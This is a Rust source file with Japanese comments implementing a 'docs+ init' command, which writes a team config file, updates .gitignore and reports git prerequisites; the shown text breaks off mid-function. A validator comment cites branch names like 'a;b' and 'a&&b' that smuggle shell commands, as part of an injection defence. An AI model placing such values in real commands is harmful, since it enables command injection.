//! `docs+ init`。導入の最初の一歩: `.docs-plus/config.toml` を作り、
//! `.docs-plus/config.local.toml` を `.gitignore` に足す。
//!
//! - 成否は `Config::load` に頼らない（前提の確認のために呼び、エラーでも止めない。設定ファイルが壊れていても、コミットが無くても動く）。
//!   自動判定は `Config::load` と同じ関数を使う（`config::detect_docs_dir`・`config::origin_head_branch`・`config::resolve_public_branch`）。
//! - すでにあるものは書き換えない（`config.toml` は作るだけ、`.gitignore` は1行足すだけ）。
//! - 前提（コミット・公開ブランチ・origin・設定ファイル）を確かめ、足りなければ手順を案内する。前提が欠けていてもエラーにしない。
//!   `Config::load` は設定ファイルを作った後に呼び、失敗しても止めない（失敗したときだけ、公開ブランチを読める範囲で決め直す）。
//! - ネットワークに出ない（fetch・push をしない）。状態 DB（`.git/docs-plus/`）も作らない。

use std::path::{Path, PathBuf};

use crate::config::{
    self, CONFIG_FILE, Config, DEFAULT_DOCS_DIRS, DEFAULT_PUBLIC_BRANCH, LOCAL_CONFIG_FILE,
    Overrides, PublicBranchFrom, REMOTE,
};
use crate::error::{Code, Error, Result};
use crate::git::{Git, background_command};

/// `.gitignore` の場所（リポジトリのルートから）。
pub const GITIGNORE_FILE: &str = ".gitignore";

/// 文書フォルダをどう決めたか。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum DocsDirFrom {
    /// `--docs-dir` の値
    Arg,
    /// 公開ブランチの直下（無ければ作業ツリー）で見つけた
    Found,
    /// 見つからないので既定（`DEFAULT_DOCS_DIRS[0]` = documents）。
    /// `config.toml` には `dirs` を書かず（コメントアウト）、`Config::load` の自動判定に任せる
    Default,
}

/// 公開ブランチをどう決めたか。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum BranchFrom {
    /// origin/HEAD が指すブランチ
    OriginHead,
    /// origin/HEAD が無いので既定（main）。
    /// `config.toml` には `public_branch` を書かず（コメントアウト）、`Config::load` の自動判定に任せる
    Default,
}

/// `config.toml` に書いた値と、その決め方。
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Detected {
    pub docs_dir: String,
    pub docs_dir_from: DocsDirFrom,
    pub public_branch: String,
    pub branch_from: BranchFrom,
}

/// `.docs-plus/config.toml` をどうしたか。
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ConfigOutcome {
    /// 無かったので作った（書いた値）
    Created(Detected),
    /// すでにあったので触らなかった
    AlreadyExists,
}

/// `.gitignore` をどうしたか。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum GitignoreOutcome {
    /// `.gitignore` が無かったので、その1行で作った
    Created,
    /// 1行足した
    Appended,
    /// すでにあったので足さなかった
    AlreadyPresent,
    /// UTF-8 として読めない（UTF-16 など）ので、触らなかった。手で足してもらう
    NotUtf8,
}

/// init の結果。表示は `render` で作る。
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct InitReport {
    /// リポジトリのルート
    pub root: PathBuf,
    pub config: ConfigOutcome,
    pub gitignore: GitignoreOutcome,
    /// `--docs-dir` が指定されたが、設定ファイルがすでにあるので使わなかった
    pub docs_dir_arg_unused: bool,
    /// `.gitignore` の確認で見つけた問題（`config.toml` が無視される・`config.local.toml` が無視されない）
    pub ignore_warnings: Vec<String>,
    /// 公開ブランチ（監査ワークフローの例の push 対象に使う）。
    /// `config.toml` の値（`config.local.toml` は見ない）、無いか読めなければ自動判定（origin/HEAD → main）。
    /// 前提の確認で使う `prereqs.public_branch`（人ごとの設定も見る）とは別
    pub public_branch: String,
    /// 導入の前提の確認
    pub prereqs: Prereqs,
}

/// コミットの有無の確認結果。git の失敗と「コミット無し」を分ける。
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Commits {
    Yes,
    No,
    /// git が失敗して確かめられなかった（理由）
    Unknown(String),
}

/// 前提の確認で分かったこと。git を呼んで集め、表示は `prereq_lines` で作る。
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Prereqs {
    /// 確かめに使った公開ブランチ（設定ファイルの値、無ければ自動判定の値）
    pub public_branch: String,
    /// その公開ブランチをどこから決めたか
    pub branch_from: PublicBranchFrom,
    /// `public_branch` を案内のコマンドにそのまま貼ってよい（git のブランチ名として正しく、シェルが解釈する文字を含まない）。
    /// 設定ファイルに書かれた値は共有されるので、貼る前に確かめる。false のときはこの名前のコマンドを案内しない
    pub branch_valid: bool,
    /// origin/HEAD が、`origin/<ブランチ>` の無いブランチ（この名前）を指している（GitHub で既定のブランチの名前を
    /// 変えたあとの古い clone など）。公開ブランチは origin/HEAD を使えず既定になったときだけ Some
    /// （設定ファイルに値があっても、人ごとの `public_branch` が空なら自動判定に進むので Some になりうる）。
    /// `origin/<既定の名前>` が無ければ、既定の名前を push する案内をしない
    pub stale_origin_head: Option<String>,
    /// どこかの ref にコミットが1つ以上あるか
    pub commits: Commits,
    /// ローカルの公開ブランチ（`refs/heads/<公開ブランチ>`）がある。読み書きの基準（OPEN_DECISIONS #20）
    pub local_public: bool,
    /// origin の公開ブランチ（`refs/remotes/origin/<公開ブランチ>`）がある（直近の fetch の時点。init は fetch しない）
    pub origin_public: bool,
    /// remote の origin がある
    pub has_origin: bool,
    /// 設定（`config.toml`・`config.local.toml`）を読み込めなかった理由（`Config::load` のエラーの文）。読めたら None。
    /// init は止めず表示で知らせる（status や search などは同じエラーで止まる）
    pub config_error: Option<String>,
    /// `HEAD` がコミットを指す（`git branch <名前>` で今のブランチから作れる）。
    /// fetch しただけでローカルにブランチが無いときは false
    pub head_commit: bool,
    /// origin のブランチ名（`refs/remotes/origin/*`、`HEAD` は除く。直近の fetch の時点）
    pub origin_branches: Vec<String>,
    /// origin/HEAD が指すブランチ（`origin_branches` の中にあるものだけ）。
    /// 無い・指す先が無い・読めないときは None（git の版によっては fetch しても origin/HEAD ができない）
    pub origin_head: Option<String>,
    /// `.gitignore` に init の書く行以外の行がある（自分で書いた行がある）
    pub own_gitignore: bool,
    /// 今のブランチ（`git symbolic-ref --short HEAD`。コミットが無くても分かる）。分からなければ None
    pub current_branch: Option<String>,
    /// 初期コミットの `git add` に並べるファイル（作業ツリーにあり、無視されないもの。リポジトリのルートからのパス）
    pub add_files: Vec<String>,
}

impl Prereqs {
    /// 確かめられる前提がすべて済んでいるか（コミット・ローカルと origin の公開ブランチ・origin・設定ファイル）。
    pub fn ok(&self) -> bool {
        self.commits == Commits::Yes
            && self.branch_valid
            && self.local_public
            && self.origin_public
            && self.has_origin
            && self.config_error.is_none()
    }
}

/// init を実行する。エラーになるのは、リポジトリの外・`--docs-dir` が不正・ファイルを読み書きできないときだけ。
pub fn run(o: &Overrides) -> Result<InitReport> {
    let start = match &o.repo {
        Some(p) => p.clone(),
        None => std::env::current_dir()?,
    };
    // Git::discover の失敗（`InvalidArgument` はリポジトリの外のとき。git を動かせないときは別の種類）だけを案内に直す
    let git = Git::discover(&start).map_err(|e| outside_repo_error(e, o.repo.is_some()))?;
    let docs_dir_arg = o.docs_dir.as_deref().map(config::clean_dir).transpose()?;
    let root = git.root().to_path_buf();

    let config = if root.join(CONFIG_FILE).exists() {
        ConfigOutcome::AlreadyExists
    } else {
        let d = detect(&git, docs_dir_arg);
        if write_config(&root, &d)? {
            ConfigOutcome::Created(d)
        } else {
            ConfigOutcome::AlreadyExists
        }
    };
    let gitignore = match ensure_gitignore(&root) {
        Ok(g) => g,
        Err(e) => {
            // 途中で失敗したとき、何ができているかが分かるようにする
            return Err(match &config {
                ConfigOutcome::Created(_) => {
                    Error::internal(format!("{}（{CONFIG_FILE} は作りました）", e.message))
                }
                ConfigOutcome::AlreadyExists => e,
            });
        }
    };
    let docs_dir_arg_unused =
        o.docs_dir.is_some() && matches!(config, ConfigOutcome::AlreadyExists);
    let ignore_warnings = check_ignore(&root);
    let mut prereqs = check_prereqs(&git);
    prereqs.own_gitignore = has_own_gitignore_lines(&root);
    // 監査の例はチームで共有するので、config.toml だけを見る（人ごとの config.local.toml は混ぜない）。
    // 知らないキーなどで読み込めなくても、値だけ拾えれば使う（読めないことは prereqs.config_error で知らせる）
    let public_branch = match &config {
        ConfigOutcome::Created(d) => d.public_branch.clone(),
        ConfigOutcome::AlreadyExists => {
            let shared = file_public_branch(&root.join(CONFIG_FILE));
            config::resolve_public_branch(&git, None, shared.as_deref()).0
        }
    };
    Ok(InitReport {
        root,
        config,
        gitignore,
        docs_dir_arg_unused,
        ignore_warnings,
        public_branch,
        prereqs,
    })
}

/// 前提を確かめる。設定は `Config::load` で読み（`--docs-dir` は渡さない。設定の `dirs` が
/// 引数の値で隠れないように。`--docs-dir` は作った config.toml に入っている）、失敗しても止めず、理由を持って続ける。
/// 公開ブランチは、読めたら `Config::load` の値。読めなければ、同じ優先順位で読める範囲で決める。
/// 設定ファイルを作った後に呼ぶ。
fn check_prereqs(git: &Git) -> Prereqs {
    let loaded = Config::load(&Overrides {
        repo: Some(git.root().to_path_buf()),
        docs_dir: None,
    });
    let (public_branch, branch_from) = match &loaded {
        Ok(c) => (c.public_branch.clone(), c.public_branch_from),
        Err(_) => tolerant_public_branch(git),
    };
    let config_error = loaded.err().map(|e| e.message);
    // 設定ファイルの値は共有されるので、案内のコマンドに貼る前に確かめる。
    // git のブランチ名として正しくても、`a;b` や `a&&b` のようにシェルが解釈する文字は含められる
    let branch_valid = public_branch
        .chars()
        .all(|c| c.is_alphanumeric() || matches!(c, '.' | '_' | '/' | '-'))
        && config::is_valid_branch_name(git, &public_branch);
    // 読み書きの基準（OPEN_DECISIONS #20）と、origin の公開ブランチ（直近の fetch の時点）
    let local_public = git
        .resolve_commit(&format!("refs/heads/{public_branch}"))
        .is_some();
    let origin_public = git
        .resolve_commit(&format!("refs/remotes/{REMOTE}/{public_branch}"))
        .is_some();
    let root = git.root();
    let origin_branches = origin_branches(git);
    let add_files = [GITIGNORE_FILE, CONFIG_FILE]
        .into_iter()
        .filter(|f| root.join(f).exists() && is_ignored(root, f) != Some(true))
        .map(str::to_string)
        .collect();
    Prereqs {
        stale_origin_head: config::origin_head_target(git)
            .filter(|_| branch_from == PublicBranchFrom::Default),
        public_branch,
        branch_from,
        branch_valid,
        commits: commit_state(git.text(&["rev-list", "-n", "1", "--all"])),
        local_public,
        origin_public,
        has_origin: git.remote_url(REMOTE).is_some(),
        config_error,
        head_commit: git.resolve_commit("HEAD").is_some(),
        origin_branches,
        origin_head: config::origin_head_branch(git),
        own_gitignore: false,
        current_branch: git
            .text(&["symbolic-ref", "--short", "HEAD"])
            .ok()
            .filter(|b| !b.is_empty()),
        add_files,
    }
}

/// origin のブランチ名（`HEAD` は除く）。分からなければ空。
fn origin_branches(git: &Git) -> Vec<String> {
    let prefix = format!("refs/remotes/{REMOTE}/");
    git.text(&["for-each-ref", "--format=%(refname)", &prefix])
        .map(|out| {
            out.lines()
                .filter_map(|r| r.strip_prefix(&prefix))
                .filter(|b| *b != "HEAD")
                .map(str::to_string)
                .collect()
        })
        .unwrap_or_default()
}

/// init が `.gitignore` に書く行と同じ意味の行（`/` 始まりも同じファイルを指す）。行末の空白は除いた行を渡す。
fn is_init_gitignore_line(line: &str) -> bool {
    line == LOCAL_CONFIG_FILE || line.strip_prefix('/') == Some(LOCAL_CONFIG_FILE)
}

/// `.gitignore` に init が書く行（`config.local.toml`）以外の行がある（空行は数えない。改行コードや末尾の改行の有無は問わない）。
/// 読めない・UTF-8 でないときは、自分で書いた行があるものとして扱う（案内を省いて行を失わせるより、余計に出す方がよい）。
fn has_own_gitignore_lines(root: &Path) -> bool {
    match std::fs::read(root.join(GITIGNORE_FILE)) {
        Ok(b) => match String::from_utf8(b) {
            Ok(text) => text
                .strip_prefix('\u{feff}')
                .unwrap_or(&text)
                .lines()
                .map(str::trim_end)
                .any(|l| !l.is_empty() && !is_init_gitignore_line(l)),
            Err(_) => true,
        },
        Err(e) => e.kind() != std::io::ErrorKind::NotFound,
    }
}

/// `git rev-list -n 1 --all` の結果からコミットの有無を決める。コマンドの失敗と「出力が空」を分ける。
fn commit_state(out: Result<String>) -> Commits {
    match out {
        Ok(s) if s.is_empty() => Commits::No,
        Ok(_) => Commits::Yes,
        Err(e) => Commits::Unknown(e.message),
    }
}

/// 設定ファイルを toml::Table として読み、`[docs] public_branch`（文字列）を返す。読めない・無ければ None。
fn file_public_branch(path: &Path) -> Option<String> {
    let table: toml::Table = std::fs::read_to_string(path).ok()?.parse().ok()?;
    table
        .get("docs")?
        .as_table()?
        .get("public_branch")?
        .as_str()
        .map(str::to_string)
}

/// `Config::load` が失敗したときの公開ブランチ。優先順位は `Config::load` と同じ `config::resolve_public_branch` で、
/// 設定ファイルを `Config` の形でなく toml::Table として読むので、知らないキーがあっても値を拾える。
fn tolerant_public_branch(git: &Git) -> (String, PublicBranchFrom) {
    let value = |file: &str| file_public_branch(&git.root().join(file));
    config::resolve_public_branch(
        git,
        value(LOCAL_CONFIG_FILE).as_deref(),
        value(CONFIG_FILE).as_deref(),
    )
}

/// origin/HEAD が指すブランチ。無ければ main。
fn detect_public_branch(git: &Git) -> (String, BranchFrom) {
    match config::origin_head_branch(git) {
        Some(b) => (b, BranchFrom::OriginHead),
        None => (DEFAULT_PUBLIC_BRANCH.to_string(), BranchFrom::Default),
    }
}

fn detect(git: &Git, docs_dir_arg: Option<String>) -> Detected {
    let (public_branch, branch_from) = detect_public_branch(git);
    let (docs_dir, docs_dir_from) = match docs_dir_arg {
        Some(d) => (d, DocsDirFrom::Arg),
        None => match config::detect_docs_dir(git, &public_branch) {
            Some(d) => (d, DocsDirFrom::Found),
            None => (DEFAULT_DOCS_DIRS[0].to_string(), DocsDirFrom::Default),
        },
    };
    Detected {
        docs_dir,
        docs_dir_from,
        public_branch,
        branch_from,
    }
}

/// TOML の文字列として正しく引用する。
fn toml_str(s: &str) -> String {
    toml::Value::String(s.to_string()).to_string()
}

fn config_toml(d: &Detected) -> String {
    // 見つからなかったときは dirs を固定しない（あとで documents/ ができても自動で探せるように）
    let dirs = if d.docs_dir_from == DocsDirFrom::Default {
        format!(
            "# 書かなければ自動で探します（documents/ か Documents/）。決めたいときは外して書きます\n\
             # dirs = [{}]\n",
            toml_str(&d.docs_dir)
        )
    } else {
        format!("dirs = [{}]\n", toml_str(&d.docs_dir))
    };
    // origin/HEAD が無いときも固定しない（あとで origin/HEAD ができたら、それに従うように）
    let branch = if d.branch_from == BranchFrom::Default {
        format!(
            "# 書かなければ origin/HEAD が指すブランチ（無ければ main）。決めたいときは外して書きます\n\
             # public_branch = {}\n",
            toml_str(&d.public_branch)
        )
    } else {
        format!("public_branch = {}\n", toml_str(&d.public_branch))
    };
    format!(
        "# docs+ の設定（チームで共通。コミットする）。docs-plus init が作りました\n\
         # 人ごとの設定（利用者名など）は .docs-plus/config.local.toml に書きます（コミットしない）\n\
         \n\
         [docs]\n\
         # 文書フォルダ（リポジトリのルートからの相対パス）\n\
         {dirs}\
         # 公開ブランチ（正本として読むブランチ）\n\
         {branch}"
    )
}

/// `config.toml` を作る。すでにあれば作らず `Ok(false)`。
fn write_config(root: &Path, d: &Detected) -> Result<bool> {
    use std::io::Write;
    let path = root.join(CONFIG_FILE);
    let fail = |e: std::io::Error| Error::internal(format!("{} を作れません: {e}", path.display()));
    if let Some(dir) = path.parent() {
        std::fs::create_dir_all(dir).map_err(fail)?;
    }
    let text = config_toml(d);
    create_new_file(&path, |f| f.write_all(text.as_bytes())).map_err(fail)
}

/// 無ければ作って `write` で書く。すでにあれば何もせず `Ok(false)`。
/// 書く途中で失敗したら、作ったファイルを消してからエラーを返す（壊れたファイルを残さない）。
fn create_new_file(
    path: &Path,
    write: impl FnOnce(&mut std::fs::File) -> std::io::Result<()>,
) -> std::io::Result<bool> {
    let mut f = match std::fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .open(path)
    {
        Ok(f) => f,
        Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => return Ok(false),
        Err(e) => return Err(e),
    };
    if let Err(e) = write(&mut f).and_then(|()| f.sync_all()) {
        drop(f);
        return Err(write_failed(path, e, std::fs::remove_file(path)));
    }
    Ok(true)
}

/// 書き込みに失敗したときのエラー。作りかけのファイルも消せなかったら、そのことを足す
/// （黙っていると、やり直しても「すでにあります」になり、壊れたファイルが残る）。
fn write_failed(path: &Path, e: std::io::Error, removed: std::io::Result<()>) -> std::io::Error {
    match removed {
        Ok(()) => e,
        Err(r) => std::io::Error::new(
            e.kind(),
            format!(
                "{e}。作りかけの {} が残っています。消してからやり直してください（消せなかった理由: {r}）",
                path.display()
            ),
        ),
    }
}

/// `.gitignore` に足す文字列。すでに行があれば None。existing が None（ファイルが無い）なら、その1行だけの内容。
fn gitignore_addition(existing: Option<&str>) -> Option<String> {
    let Some(text) = existing else {
        return Some(format!("{LOCAL_CONFIG_FILE}\n"));
    };
    // 先頭の BOM は行の一部ではない
    let text = text.strip_prefix('\u{feff}').unwrap_or(text);
    // git が取り除くのは行末の空白だけ（行頭に空白がある行はルールとして効かない）
    if text.lines().map(str::trim_end).any(is_init_gitignore_line) {
        return None;
    }
    let nl = if text.contains("\r\n") { "\r\n" } else { "\n" };
    let lead = if text.is_empty() || text.ends_with('\n') {
        ""
    } else {
        nl
    };
    Some(format!("{lead}{LOCAL_CONFIG_FILE}{nl}"))
}

/// `.gitignore` に `config.local.toml` の行が無ければ足す（追記だけ。ファイルが無ければ作る）。
fn ensure_gitignore(root: &Path) -> Result<GitignoreOutcome> {
    use std::io::Write;
    let path = root.join(GITIGNORE_FILE);
    let existing = match std::fs::read(&path) {
        Ok(b) => match String::from_utf8(b) {
            Ok(s) => Some(s),
            Err(_) => return Ok(GitignoreOutcome::NotUtf8),
        },
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => None,
        Err(e) => {
            return Err(Error::internal(format!(
                "{} を読めません: {e}",
                path.display()
            )));
        }
    };
    let Some(add) = gitignore_addition(existing.as_deref()) else {
        return Ok(GitignoreOutcome::AlreadyPresent);
    };
    let fail = |e: std::io::Error| Error::internal(format!("{} に書けません: {e}", path.display()));
    let mut f = std::fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(&path)
        .map_err(fail)?;
    f.write_all(add.as_bytes()).map_err(fail)?;
    Ok(if existing.is_none() {
        GitignoreOutcome::Created
    } else {
        GitignoreOutcome::Appended
    })
}

/// `git -C <root> <args>` の終了コードを、0 = Some(true)、1 = Some(false)、それ以外 = None にする。
fn git_yes_no(root: &Path, args: &[&str]) -> Option<bool> {
    let out = background_command("git")
        .arg("-C")
        .arg(root)
        .args(args)
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .status()
        .ok()?;
    match out.code() {
        Some(0) => Some(true),
        Some(1) => Some(false),
        _ => None,
    }
}

/// `git check-ignore -q` の結果。無視される = Some(true)、されない = Some(false)、分からない = None。
/// コミット済みのファイルは、.gitignore の行に当たっても「無視されない」になる。
fn is_ignored(root: &Path, rel: &str) -> Option<bool> {
    git_yes_no(root, &["check-ignore", "-q", "--", rel])
}

/// .gitignore などの行だけで判定した結果（コミット済みかどうかは見ない）。
fn is_ignored_by_rules(root: &Path, rel: &str) -> Option<bool> {
    git_yes_no(root, &["check-ignore", "-q", "--no-index", "--", rel])
}

/// コミット済み（インデックスにある）か。
fn is_tracked(root: &Path, rel: &str) -> Option<bool> {
    git_yes_no(root, &["ls-files", "--error-unmatch", "--", rel])
}

/// `.gitignore`（と他の除外設定）の結果、`config.toml` がコミットでき、`config.local.toml` がコミットされないかを確かめる。
/// おかしければ警告の文を返す（ファイルは書き換えない）。
fn check_ignore(root: &Path) -> Vec<String> {
    let mut w = Vec::new();
    if is_ignored(root, CONFIG_FILE) == Some(true) {
        w.push(format!(
            "{CONFIG_FILE} が git に無視されます（.gitignore の {} のような広い書き方に注意）。チームで共有するため、.gitignore を直して無視されないようにしてください",
            ".docs-plus/"
        ));
    }
    // すでにコミットされていると、.gitignore を直しても無視されない。先に確かめて、案内を分ける
    if is_tracked(root, LOCAL_CONFIG_FILE) == Some(true) {
        // :/ はリポジトリのルートからのパス（サブフォルダで打っても通る）。cmd.exe では単引用符が引用にならないので囲まない
        w.push(format!(
            "{LOCAL_CONFIG_FILE} がすでにコミットされています。.gitignore の行はコミット済みのファイルには効きません。\n\
             git rm --cached :/{LOCAL_CONFIG_FILE} でコミットから外してください（自分の手元のファイルは残ります。コミットすると、ほかの人の手元からは pull で消えます。手で変えている人は pull が止まるので、ファイルを退避して pull し、あとで戻してもらってください）"
        ));
    }
    if is_ignored_by_rules(root, LOCAL_CONFIG_FILE) == Some(false) {
        w.push(format!(
            "{LOCAL_CONFIG_FILE} が git に無視されません（後ろの行の否定などが原因かもしれません）。人ごとの設定を誤ってコミットしないよう、.gitignore を確かめてください"
        ));
    }
    w
}

/// 監査ワークフローの例（`init-examples/audit.yml`）。push の対象を公開ブランチにして返す。
pub fn audit_workflow(public_branch: &str) -> String {
    const TEMPLATE: &str = include_str!("init-examples/audit.yml");
    // テンプレートの push の対象（1か所だけ）を、init が判定した公開ブランチの名前に置き換えて表示する。
    // テンプレートのコメントは利用者向けなので、この置き換えの前提はここにだけ書く。
    const PLACEHOLDER: &str = "branches: [main]";
    debug_assert_eq!(TEMPLATE.matches(PLACEHOLDER).count(), 1);
    TEMPLATE.replacen(
        PLACEHOLDER,
        &format!("branches: [{}]", yaml_str(public_branch)),
        1,
    )
}

/// YAML の文字列。ブランチ名としてよくある形（英字で始まり、英数字と `._/-` だけ）はそのまま、
/// それ以外（数字で始まる・true などの予約語・記号を含む）は単引用符で囲む。
fn yaml_str(s: &str) -> String {
    const RESERVED: [&str; 11] = [
        "true", "false", "null", "yes", "no", "on", "off", "y", "n", "~", "",
    ];
    let plain = s.starts_with(|c: char| c.is_ascii_alphabetic())
        && s.chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '/' | '-'))
        && !RESERVED.contains(&s.to_ascii_lowercase().as_str());
    if plain {
        s.to_string()
    } else {
        format!("'{}'", s.replace('\'', "''"))
    }
}

/// 結果を表示用の文字列にする（節ごとの行を空行でつなぐ。最後は改行で終わる）。
pub fn render(r: &InitReport) -> String {
    let sections: Vec<Vec<String>> = vec![
        vec![format!("docs+ init: {}", r.root.display())],
        files_lines(r),
        prereq_lines(&r.prereqs),
    ];
    let mut out = sections
        .iter()
        .map(|lines| lines.join("\n"))
        .collect::<Vec<_>>()
        .join("\n\n");
    out.push('\n');
    out
}

fn docs_dir_label(d: &Detected) -> String {
    let dir = if d.docs_dir.is_empty() {
        "リポジトリ全体".to_string()
    } else {
        format!("{}/", d.docs_dir)
    };
    let from = match d.docs_dir_from {
        DocsDirFrom::Arg => "--docs-dir の値",
        DocsDirFrom::Found => "自動で見つけました",
        DocsDirFrom::Default => {
            return "見つからないので既定（設定には書かず、自動で探します）".to_string();
        }
    };
    format!("{dir}（{from}）")
}

fn branch_label(d: &Detected) -> String {
    let from = match d.branch_from {
        BranchFrom::OriginHead => "origin/HEAD が指すブランチ",
        BranchFrom::Default => "origin/HEAD が無いので既定。設定には書かず、自動で決めます",
    };
    format!("{}（{from}）", d.public_branch)
}

/// 「注意:」の行。複数行の文（TOML のエラーなど）は、続きの行を字下げする。
fn note(w: &str) -> String {
    format!("  注意: {}", w.trim_end().replace('\n', "\n    "))
}

/// 「設定ファイル」の節の行。
fn files_lines(r: &InitReport) -> Vec<String> {
    let mut lines = vec!["設定ファイル:".to_string()];
    let mut to_commit: Vec<&str> = Vec::new();
    match &r.config {
        ConfigOutcome::Created(d) => {
            to_commit.push(CONFIG_FILE);
            lines.push(format!("  作りました: {CONFIG_FILE}"));
            lines.push(format!("    文書フォルダ: {}", docs_dir_label(d)));
            lines.push(format!("    公開ブランチ: {}", branch_label(d)));
        }
        ConfigOutcome::AlreadyExists => {
            lines.push(format!(
                "  作りませんでした: {CONFIG_FILE} はすでにあります（上書きしません）"
            ));
            if r.docs_dir_arg_unused {
                lines.push(
                    "  --docs-dir は使いませんでした（設定ファイルがすでにあるため）".to_string(),
                );
            }
        }
    }
    match r.gitignore {
        GitignoreOutcome::Created => {
            to_commit.push(GITIGNORE_FILE);
            lines.push(format!(
                "  作りました: {GITIGNORE_FILE}（{LOCAL_CONFIG_FILE} の1行）"
            ));
        }
        GitignoreOutcome::Appended => {
            to_commit.push(GITIGNORE_FILE);
            lines.push(format!(
                "  足しました: {GITIGNORE_FILE} に {LOCAL_CONFIG_FILE}"
            ));
        }
        GitignoreOutcome::AlreadyPresent => lines.push(format!(
            "  足しませんでした: {GITIGNORE_FILE} にはすでに {LOCAL_CONFIG_FILE} があります"
        )),
        GitignoreOutcome::NotUtf8 => lines.push(format!(
            "  足せませんでした: {GITIGNORE_FILE} が UTF-8 として読めません。手で {LOCAL_CONFIG_FILE} の1行を足してください"
        )),
    }
    for w in &r.ignore_warnings {
        lines.push(note(w));
    }
    if !to_commit.is_empty() {
        let tail = if to_commit.contains(&CONFIG_FILE) {
            format!("（{CONFIG_FILE} はチームで共通の設定です）")
        } else {
            String::new()
        };
        lines.push(format!(
            "  コミットしてください: {}{tail}",
            to_commit.join("、")
        ));
    }
    lines
}

/// git のリポジトリの外で実行されたときに、エラーの文に足す始め方（`--repo` を指定していないときだけ）。
const NOT_A_REPO_HINT: &str = "docs+ はコードのリポジトリの中に置きます。新しく始めるなら git init -b main（または GitHub でリポジトリを作って git clone）してから、もう一度 docs-plus init を実行してください";
/// `--repo` を指定したのにリポジトリではなかったときの案内（git init は勧めない）。
const BAD_REPO_HINT: &str =
    "--repo で指定したパスを確かめてください（リポジトリの中のフォルダを指します）";

/// `Git::discover` が「リポジトリではない」ときのエラーの書き出し。
const NOT_A_REPO_PREFIX: &str = "git のリポジトリではありません";

/// `Git::discover` の失敗を、init 向けの案内つきのエラーにする。
/// 案内を足すのは「リポジトリではない」（`InvalidArgument`）ときだけ。
/// フォルダが無い・ファイルのとき（同じ `InvalidArgument`。discover が直し方を書いている）と、
/// 理由つきで開けないとき（所有者違いの safe.directory など・git を実行できない: `Code::Git`）は、理由を捨てずそのまま返す。
fn outside_repo_error(e: Error, repo_given: bool) -> Error {
    if e.code != Code::InvalidArgument || !e.message.starts_with(NOT_A_REPO_PREFIX) {
        return e;
    }
    let hint = if repo_given {
        BAD_REPO_HINT
    } else {
        NOT_A_REPO_HINT
    };
    Error::invalid(format!("{}\n{hint}", e.message))
}

/// 手順の字下げ（項目より深く）。
const STEP: &str = "       ";

/// 案内に並べる origin のブランチ名の数の上限。大きいリポジトリでは何百にもなり、1 行が読めなくなるので、
/// 選ぶ手がかりになる数だけ出して残りは git branch -r に任せる（5 は目安で、測ってはいない）
const MAX_LISTED_BRANCHES: usize = 5;

/// ブランチ名を「、」でつなぐ。`MAX_LISTED_BRANCHES` を超えたら、残りは個数だけにする。
fn list_branches(branches: &[String]) -> String {
    let shown = branches
        .iter()
        .take(MAX_LISTED_BRANCHES)
        .cloned()
        .collect::<Vec<_>>()
        .join("、");
    match branches.len().checked_sub(MAX_LISTED_BRANCHES) {
        Some(rest) if rest > 0 => format!("{shown} ほか {rest} 個"),
        _ => shown,
    }
}

fn branch_from_label(p: &Prereqs) -> &'static str {
    match p.branch_from {
        PublicBranchFrom::LocalConfig => ".docs-plus/config.local.toml の public_branch",
        PublicBranchFrom::SharedConfig => ".docs-plus/config.toml の public_branch",
        PublicBranchFrom::OriginHead => "origin/HEAD が指すブランチ",
        PublicBranchFrom::Default => "origin/HEAD が無いので既定",
    }
}

/// 手順の行を足す（`depth` が深いほど字下げする）。
fn step(l: &mut Vec<String>, depth: usize, text: String) {
    l.push(format!("{STEP}{}{text}", "  ".repeat(depth)));
}

/// 公開ブランチの値を決めたファイル。`config.local.toml` の値は `config.toml` より優先されるので、書き換えるのはこちら。
fn branch_file(p: &Prereqs) -> &'static str {
    if p.branch_from == PublicBranchFrom::LocalConfig {
        LOCAL_CONFIG_FILE
    } else {
        CONFIG_FILE
    }
}

/// init が作った `.gitignore`・`config.toml` と同じ名前のファイルが GitHub 側にあると、origin のブランチを
/// 取り出す操作（`then`。`then_short` は文中の短い呼び方）は、まだ追跡していない同じ名前のファイルを
/// 上書きしないので止まる。退避してから進める案内。退避するファイルが無ければ None。
fn move_aside_note(p: &Prereqs, then: &str, then_short: &str) -> Option<String> {
    let aside: Vec<&str> = [GITIGNORE_FILE, CONFIG_FILE]
        .into_iter()
        .filter(|f| p.add_files.iter().any(|a| a == f))
        .collect();
    if aside.is_empty() {
        return None;
    }
    let names = aside.join("、");
    // 1 つだけのときは「どちらか」と言わない。2 つのときは、片方だけでも止まることが読み取れるようにする
    let mut text = if aside.len() == 1 {
        format!(
            "GitHub 側にも {names} があると、そのあとの {then} は、ここにある {names} で止まります。{names} を退避してから {then_short} し、もう一度 docs-plus init を実行してください"
        )
    } else {
        format!(
            "GitHub 側に {names} のどちらかがあれば（片方だけでも）、そのあとの {then} は、GitHub 側にあるものと同じ名前の、ここのファイルで止まります。GitHub 側にあるものと同じ名前のファイルを退避してから {then_short} し、もう一度 docs-plus init を実行してください"
        )
    };
    if aside.contains(&GITIGNORE_FILE) && p.own_gitignore {
        text.push_str(&format!(
            "。{GITIGNORE_FILE} を退避したとき、{GITIGNORE_FILE} に自分で書いた行は、{then_short} のあとの {GITIGNORE_FILE} には入りません（GitHub 側の内容になります）。要る行は、退避した {GITIGNORE_FILE} から戻してください"
        ));
    }
    Some(text)
}

/// 「設定ファイル」の前提の行。
fn config_lines(p: &Prereqs, shown: &str, l: &mut Vec<String>) {
    match &p.config_error {
        None => l.push("  [済] 設定ファイルを読めます".to_string()),
        Some(e) => {
            // 2行目以降は手順と同じ深さに字下げして続ける
            let mut it = e.lines();
            l.push(format!(
                "  [未] 設定の読み込みに失敗しました: {}",
                it.next().unwrap_or("")
            ));
            for rest in it {
